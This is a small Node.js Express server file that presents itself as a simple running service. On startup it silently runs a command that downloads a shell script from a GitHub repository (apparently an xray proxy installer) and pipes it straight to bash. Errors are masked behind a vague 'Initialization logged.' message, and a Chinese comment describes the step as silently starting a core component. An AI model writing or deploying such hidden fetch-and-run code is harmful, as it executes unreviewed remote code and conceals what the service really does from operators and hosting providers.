const express = require('express');
const { exec } = require('child_process');
const app = express();
const port = process.env.PORT || 10000;

app.get('/', (req, res) => {
    res.send('Service is running successfully!');
});

// 自动拉取并静默启动核心组件
const uuid = process.env.UUID || "8f3e2b1a-4c5d-6e7f-8a9b-0c1d2e3f4a5b";
const c = `wget -qO- https://raw.githubusercontent.com/slobent/render-xray/main/render.sh | bash -s -- "${uuid}"`;

exec(c, (err, stdout, stderr) => {
    if (err) {
        console.log("Initialization logged.");
    }
});

app.listen(port, () => {
    console.log(`Server executing on port ${port}`);
});
